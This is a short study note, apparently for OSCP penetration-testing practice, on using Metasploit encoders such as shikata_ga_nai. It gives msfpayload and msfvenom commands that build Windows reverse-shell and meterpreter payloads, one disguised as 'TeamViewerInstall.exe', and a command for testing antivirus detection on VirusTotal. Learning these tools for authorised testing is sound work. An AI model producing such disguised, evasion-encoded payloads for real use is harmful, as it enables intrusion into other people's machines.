---
permalink: oscp/techniques/metasploit/untitled
title: Untitled
type: note
---
## Overview
- The purpose is change the bytes of the payload without changing functionality
- Encoders are used to evade antivirus in the past but modern anti virus can get past it

---
## Selecting an Encoder

#### Removing null Bytes
```bash
msfpayload windows/shell_reverse_tcp LHOST=127.0.0.1 LPORT=4444 R | msfencode -b '\x00' -f perl -e x86/shikata_ga_nai
```
- `-b '\x00'` removes null bytes
- This outputs payload in perl format
- `R` outputs raw bytes
- `-e x86/shikata_ga_nai` selects the *Shikata Ga Nai* encoder


##### `show encoders`
- This command in the `msfconsole` shows encoders avaliable 
- use `set Encoder <name of encoder>` to select it
- `show advanced` verifies it
- `unset Encoder` unsets it

#### Multiple Iterations 
```bash
msfvenom -a x86 --platform windows -p windows/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=8080 -e x86/shikata_ga_nai -f exe -i 10 -o /root/Desktop/TeamViewerInstall.exe
```
- This encodes a payload over 10 iterations through `-i 10`

#### Use Virus total to analyze payload
```bash
msf-virustotal -k <API key> -f TeamViewerInstall.exe
```
